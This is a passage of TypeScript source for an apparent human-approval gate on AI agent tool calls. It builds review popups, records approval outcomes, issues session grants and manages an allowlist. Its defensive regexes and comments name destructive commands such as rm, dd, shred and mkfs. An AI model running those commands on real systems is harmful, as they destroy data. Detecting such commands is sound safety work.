  private contextFor(exec: ToolExecutionLike, reason: string): AskContext {
    const workspace = cwdOf(exec)
    return buildAskContext({
      tool: exec.name,
      args: exec.arguments ?? {},
      commandText: exec.commandText,
      cwd: workspace,
      workspaceRoot: workspace,
      files: eventFiles(exec),
      ruleReason: reason,
      callId: exec.callId,
      knobs: { permissionPreset: this.presetOf(exec) },
      ...this.scriptReviewFor(exec, workspace),
    })
  }

  /**
   * An ask plus the card the human actually needs, in the host's presentation-only field.
   *
   * The plan's B4 clause lists five things for the popup — the redacted command,
   * the files with their true total, the category, the reversibility and the tier
   * knobs. `reason` alone cannot carry them: it is the audited string, and `REASON_MAX`
   * truncates at 200 characters. `displayReason` is the host's own channel for
   * presentation that never enters the audit pair, so the card goes there — starting
   * with the audited reason (why the gate is asking at all), then the redacted
   * command, the file list, the language-neutral tokens and the sentence about what
   * each button costs. Without the command line a person is asked to approve an
   * operation they cannot read, which is the complaint this task exists to fix.
   */
  private askDecision(askCtx: AskContext, reason: string, modelFlagged = false, modelNote?: string): PreToolDecisionLike {
    // `reason` stays the audit string: short, English, machine-tokened. Everything a
    // person reads goes into `displayReason`, which the host resolves by UI locale
    // (`zh` here; the other seven fall back to `en`) and never persists.
    const kinds = askDoubtKinds(askCtx, { modelFlagged })
    // The grader's own words ride along when there are any (issue #3) — marked as what
    // they are, an opinion from a second model, never a rule finding.
    const tail = (word: string): string => (modelNote === undefined || modelNote === '' ? '' : `  ·  ${word}${modelNote}`)
    return {
      kind: 'ask',
      reason,
      displayReason: {
        zh: `${humanBrief(askCtx, 'zh', kinds)}${tail('模型审查意见：')}`,
        en: `${humanBrief(askCtx, 'en', kinds)}${tail('risk model says: ')}`,
      },
    }
  }

  /**
   * Record the human's terminal answer for one tracked ask. This is the primary
   * channel, driven by the `approval/request` observer, which sees the closed
   * outcome (`allowed-once` / `rejected` / `cancelled` / `unavailable`) without
   * having to parse any reason text.
   *
   * Consuming the entry is the entire de-duplication rule: a second call for the
   * same ask — or a later `tools/result` — finds nothing and records nothing.
   * @returns whether an ask was settled.
   */
  settleAskOutcome(callId: string, outcome: string): boolean {
    if (callId === '') return false
    const key = `id:${callId}`
    const ask = this.pendingAsks.get(key)
    if (ask === undefined) return false
    this.pendingAsks.delete(key)
    this.recordAskOutcome(ask, outcome)
    return true
  }

  /**
   * Settle after the call finished (`tools/result`): the fallback channel for an
   * ask whose approval never surfaced to the observer (no approval service, a
   * missing `callId`, or an earlier listener short-circuiting the waterfall).
   * Also settles a pending learning candidate: a result for one means the human
   * approved it and it actually executed — one confirmation.
   */
  settleExecution(exec: ToolExecutionLike, result?: ToolResultLike): void {
    // The call is over: no further in-call approval can arrive for it, so the
    // clearance must not linger.
    this.forgetCleared(typeof exec.callId === 'string' ? exec.callId : '')
    this.settleAskFromResult(exec, result)

    const callKey = canonicalizeCall(exec.name, exec.arguments ?? {})
    const candidate = this.pending.get(callKey)
    if (candidate === undefined) return
    this.pending.delete(callKey)
    if (!this.liveRiskLearning().enabled) return
    this.withLearningSession(exec, () => { this.learning.confirm(candidate.key, candidate.fp, candidate.ctx) })
    this.recordEvent(exec, 'learned', `confirmed ${candidate.key} (${candidate.fp})`, { risk: 'neutral', verdict: 'learned-confirm', category: 'neutral' })
  }

  /**
   * Promote a pending learning candidate to a session-level grant: the same
   * operation auto-passes for the rest of the session (bounded by TTL and
   * max-uses) without waiting for human confirmations. This is the "one-click
   * allow in session" shortcut the settings card can expose.
   *
   * @returns `true` when a pending candidate was promoted.
   */
  approveSessionGrant(exec: ToolExecutionLike): boolean {
    const callKey = canonicalizeCall(exec.name, exec.arguments ?? {})
    const candidate = this.pending.get(callKey)
    if (candidate === undefined) return false
    this.pending.delete(callKey)
    // Record the learning confirmation so sediment also benefits.
    if (this.liveRiskLearning().enabled) {
      this.learning.confirm(candidate.key, candidate.fp, candidate.ctx)
    }
    this.grants.mint({
      tool: exec.name,
      fingerprint: callKey,
      decidedBy: 'human',
      parentAuthorized: exec.parentAuthorized !== false,
      ttlMs: this.options.grantTtlMs ?? 5 * 60_000,
      maxUses: this.options.grantMaxUses ?? 1,
    })
    this.untrackAsk(exec)
    this.recordEvent(exec, 'learned', `approved session grant (${candidate.key}, ${candidate.fp})`, { risk: 'neutral', verdict: 'learned-granted', category: 'neutral' })
    return true
  }

  /** Classify one `tools/result` payload into the ask's terminal outcome. */
  private settleAskFromResult(exec: ToolExecutionLike, result: ToolResultLike | undefined): void {
    const key = this.askKey(exec)
    const ask = this.pendingAsks.get(key)
    if (ask === undefined) return
    const message = typeof result?.error?.message === 'string' ? result.error.message : ''
    const failed = result?.isError === true
    let outcome: string
    if (!failed) outcome = 'allowed-once'
    else if (/rejected tool/i.test(message)) outcome = 'rejected'
    else if (/was cancelled/i.test(message)) outcome = 'cancelled'
    else if (/approval/i.test(message)) outcome = 'unavailable'
    // The human allowed it and the tool failed on its own afterwards.
    else outcome = 'allowed-once'
    this.pendingAsks.delete(key)
    this.recordAskOutcome(ask, outcome)
  }

  /**
   * Write one terminal event from the ask's snapshotted context. The observer
   * has no execution object of its own, so everything here comes from what
   * {@link trackAsk} captured when the ask was recorded.
   */
  private recordAskOutcome(ask: PendingAsk, outcome: string): void {
    const exec: ToolExecutionLike = {
      name: ask.tool,
      arguments: {},
      sessionId: ask.sessionId,
      cwd: ask.baseDir,
    }
    if (outcome === 'allowed-once') {
      const learning = this.liveRiskLearning()
      // Report the post-approval progress: a registered candidate is confirmed
      // by `tools/result` right after this, so it counts as this approval.
      const key = ask.learningKey ?? learnKey(ask.tool, 'neutral')
      const learningCount = learning.enabled
        ? this.learning.count(key) + (ask.learningKey === undefined ? 0 : 1)
        : undefined
      this.recordEvent(exec, 'manual-approved', ask.reason, {
        verdict: 'human-approved',
        files: ask.files,
        humanBrief: ask.humanBrief,
        humanCommand: ask.humanCommand,
        doubtKinds: ask.doubtKinds,
        learningCount,
        threshold: learning.enabled ? learning.threshold : undefined,
      })
      return
    }
    if (outcome === 'rejected') {
      this.recordEvent(exec, 'manual-rejected', ask.reason, { verdict: 'human-rejected', files: ask.files, humanBrief: ask.humanBrief, humanCommand: ask.humanCommand, doubtKinds: ask.doubtKinds })
      return
    }
    if (outcome === 'cancelled') {
      this.recordEvent(exec, 'manual-cancelled', ask.reason, { verdict: 'human-cancelled', files: ask.files, humanBrief: ask.humanBrief, humanCommand: ask.humanCommand, doubtKinds: ask.doubtKinds })
      return
    }
    // `unavailable`: no human was involved — the ask degraded to a denial.
    this.recordEvent(exec, 'deny', ask.reason, { verdict: 'no-approval-channel', files: ask.files })
  }

  // ---- Learning-store management (the settings UI's sediment view) ----

  /** The live confirmation threshold the sediment view compares counts against. */
  learningThreshold(): number {
    return this.liveRiskLearning().threshold
  }

  /** Terminate one key's learning, or drop a single sedimented sample. */
  learningReset(key: string, fp?: string): void {
    if (fp !== undefined) this.learning.dropSample(key, fp)
    else this.learning.resetKey(key)
  }

  /**
   * One minimal completion through the currently configured receiver (host
   * model group or custom endpoint) with latency — the settings card's
   * "health test". Never throws; failures come back as `ok: false` + detail.
   */
  async healthCheck(): Promise<{ ok: boolean; ms: number; detail: string }> {
    const now = this.options.now ?? Date.now
    const start = now()
    const done = (ok: boolean, detail: string): { ok: boolean; ms: number; detail: string } => ({ ok, ms: now() - start, detail })
    try {
      const cfg = this.options.readClassifyConfig?.()
      if (this.liveClassifySource() === 'host') {
        if (this.options.hostLlm === undefined) return done(false, 'host llm service unavailable')
        const selection = this.hostModel() ?? DEFAULT_HOST_MODEL
        const r = await completeViaHost(this.options.hostLlm, selection, 'Reply with exactly: OK', 'ping', cfg?.timeoutMs ?? 20_000, { effort: this.hostEffort() })
        return r.ok ? done(true, `${selection.provider}/${selection.model} → ${r.content.trim().slice(0, 60) || 'ok'}`) : done(false, r.error ?? 'host llm call failed')
      }
      if (cfg?.endpoint === undefined || cfg.endpoint === '' || cfg?.model === undefined || cfg.model === '') {
        return done(false, 'custom endpoint/model not configured')
      }
      const r = await chatCompletion(cfg, 'Reply with exactly: OK', 'ping')
      if (r.ok) return done(true, `${cfg.model} → ${r.content.trim().slice(0, 60) || 'ok'}`)
      // Name the failing leg of the endpoint/model/key triple when possible.
      const why = r.error === 'timeout'
        ? `timeout after ${cfg.timeoutMs ?? 20_000} ms`
        : r.status === 401 || r.status === 403
          ? `HTTP ${r.status} — API key rejected`
          : r.status === 404
            ? 'HTTP 404 — endpoint path or model id not found'
            : r.status !== undefined
              ? `HTTP ${r.status} — request rejected (check model id / endpoint shape)`
              : 'network error (endpoint unreachable)'
      return done(false, why)
    } catch (e) {
      return done(false, String((e as Error)?.message ?? e))
    }
  }

  /** Mint a precise session grant bound to a canonical call fingerprint. */
  grant(exec: ToolExecutionLike, maxUses: number, ttlMs: number): void {
    const args = exec.arguments ?? {}
    this.grants.mint({
      tool: exec.name,
      fingerprint: canonicalizeCall(exec.name, args),
      decidedBy: 'human',
      parentAuthorized: exec.parentAuthorized !== false,
      ttlMs,
      maxUses,
    })
  }

  /**
   * Grant "repeat this call for the current session" (the always-confirm panel's
   * first extended allow button): mint a bounded session grant for the exact
   * call so an identical re-run this session passes without asking again.
   */
  approveRepeat(exec: ToolExecutionLike, maxUses = this.options.grantMaxUses ?? 3, ttlMs = this.options.grantTtlMs ?? 5 * 60_000): void {
    this.grant(exec, maxUses, ttlMs)
  }

  /**
   * Grant "allow every occurrence of this command" (the always-confirm panel's
   * second extended allow button): persist the command into the rules' `allow`
   * whitelist and reload. Prefers the settings-backed writer (the namespace's
   * watch triggers the reload once the write lands); falls back to the rules
   * file when no settings scope is wired. Returns the write verdict.
   */
  approveAllowEverywhere(commandWord: string, reason = 'permissive allow-everywhere'): boolean {
    const writer = this.options.allowlistWriter
    if (writer !== undefined && writer.append(commandWord, reason)) return true
    if (!this.options.rulesFile) return false
    if (!appendAllowCommand(this.options.rulesFile, commandWord, reason)) return false
    return this.reload()
  }

  /**
   * Read-only view of the current allow-list command patterns (whitelist).
   * Reads the settings document when the namespace is configured, else the
   * rules file.
   */
  allowlist(): readonly string[] {
    const doc = this.options.readRulesDocument?.()
    if (doc !== undefined) return listAllowFromRulesDoc(doc)
    if (!this.options.rulesFile) return []
    return listAllowCommands(this.options.rulesFile)
  }

  /**
   * Replace the whitelist with exactly the given command patterns and reload.
   * Prefers the settings-backed writer; falls back to the rules file when no
   * settings scope is wired. Returns the write verdict (false when neither
   * sink is available or the write failed).
   */
  setAllowlist(patterns: readonly string[]): boolean {
    const writer = this.options.allowlistWriter
    if (writer !== undefined && writer.replace(patterns, 'permissive allowlist')) return true
    if (!this.options.rulesFile) return false
    if (!replaceAllowCommands(this.options.rulesFile, patterns)) return false
    return this.reload()
  }
}

function readFileSafe(p: string): string {
  try {
    return readFileSync(p, 'utf8')
  } catch {
    return ''
  }
}

/** Path-ish tokens and bare filenames lifted out of a command string. */
const COMMAND_PATH_RE = /(?:~\/|\/|\.\/)?[\w@.-]+[\\/][\w@.\\/-]+/g
const COMMAND_FILE_RE = /[\w@.-]+\.(?:md|js|json|ya?ml|env|txt|py|ts|tsx|css|html|log|mjs|cjs|sh|ps1|toml|ini|cfg|conf)/gi
/** A bare filename (no separator) still names a real target. */
const BARE_FILE_RE = /^[\w@.-]+\.(?:md|js|json|ya?ml|env|txt|py|ts|tsx|css|html|log|mjs|cjs|sh|ps1|toml|ini|cfg|conf)$/i

/**
 * Paths one decision concerns, for the review page's file chips and snapshots.
 * Explicit argument candidates win (edit/write/read style tools); otherwise the
 * paths are lifted from a write-shaped shell command only — a read command
 * (cat/tail/grep) changes nothing, so its paths would be false positives.
 */
function eventFiles(exec: ToolExecutionLike): readonly string[] {
  const out: string[] = []
  const seen = new Set<string>()
  const add = (value: unknown): void => {
    if (typeof value !== 'string') return
    const seg = value.trim()
    if (seg.length < 3 || seg.length > 1024) return
    if (/^(https?:|data:|blob:)/i.test(seg)) return
    if (!seg.includes('/') && !seg.includes('\\') && !BARE_FILE_RE.test(seg)) return
    if (seen.has(seg)) return
    seen.add(seg)
    out.push(seg)
  }

  for (const candidate of extractPathCandidates(exec.arguments ?? {})) add(candidate)

  if (out.length === 0) {
    const raw = typeof exec.arguments?.command === 'string'
      ? exec.arguments.command
      : (exec.commandText ?? '')
    if (raw !== '') {
      // Strip stderr suppression (2>/dev/null, 2>&1) — a read command's idiom,
      // never a write target.
      const clean = raw.replace(/2>>?\/dev\/null/g, ' ').replace(/2>&1/g, ' ')
      const hasWrite = /(^|[;&|]\s*)(touch|cp|mv|rm|tee|mkdir|rmdir|install|dd|truncate|shred|chmod|chown|chgrp)\b/i.test(clean)
        || /(^|[;&|]\s*)(sed|perl|python|node|ruby)\b[^;|]*\s-i\b/i.test(clean)
        || /(^|[;&|]\s*)(curl|wget)\b[^;|]*\s(-o|--output|-O)\b/i.test(clean)
        || /(^|[;&|]\s*)(npm|pnpm|yarn|pip|pip3|gem|go|brew)\b[^;|]*\s(install|add|update|remove|uninstall)\b/i.test(clean)
        || />>?|&>/.test(clean.replace(/[^<>=]/g, '').replace(/<<+/g, ''))
      if (hasWrite) {
        for (const m of clean.matchAll(COMMAND_PATH_RE)) add(m[0])
        for (const m of clean.matchAll(COMMAND_FILE_RE)) add(m[0])
      }
    }
  }
  return out.slice(0, 8)
}

/** Keyword → matcher cache (the blacklist is editable at runtime). */
const keywordMatchers = new Map<string, RegExp>()

/**
 * Build the matcher for one blacklist keyword. An ASCII-edged keyword is matched
 * against identifier characters — letters, digits, `_` and `-` — so it can no
 * longer veto a longer identifier that merely contains it: `format` no longer
 * matches the PowerShell cmdlet `Format-Table`, while `mkfs` still matches
 * `mkfs.ext4` (`.` ends the identifier). A keyword ending in punctuation keeps
 * its literal edge (a device target keyword still matches its argument), and CJK
 * keywords (no `\w` edges) stay plain substrings.
 */
function keywordMatcher(keyword: string): RegExp {
  const cached = keywordMatchers.get(keyword)
  if (cached !== undefined) return cached
  const needle = keyword.trim().replace(/\s+/g, ' ')
  const escaped = needle.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')
  const lead = /^\w/.test(needle) ? '(?<![A-Za-z0-9_-])' : ''
  const trail = /\w$/.test(needle) ? '(?![A-Za-z0-9_-])' : ''
  const re = new RegExp(`${lead}${escaped}${trail}`, 'i')
  keywordMatchers.set(keyword, re)
  return re
}

function randomId(): string {
  return Math.random().toString(36).slice(2, 10) + Date.now().toString(36)
}
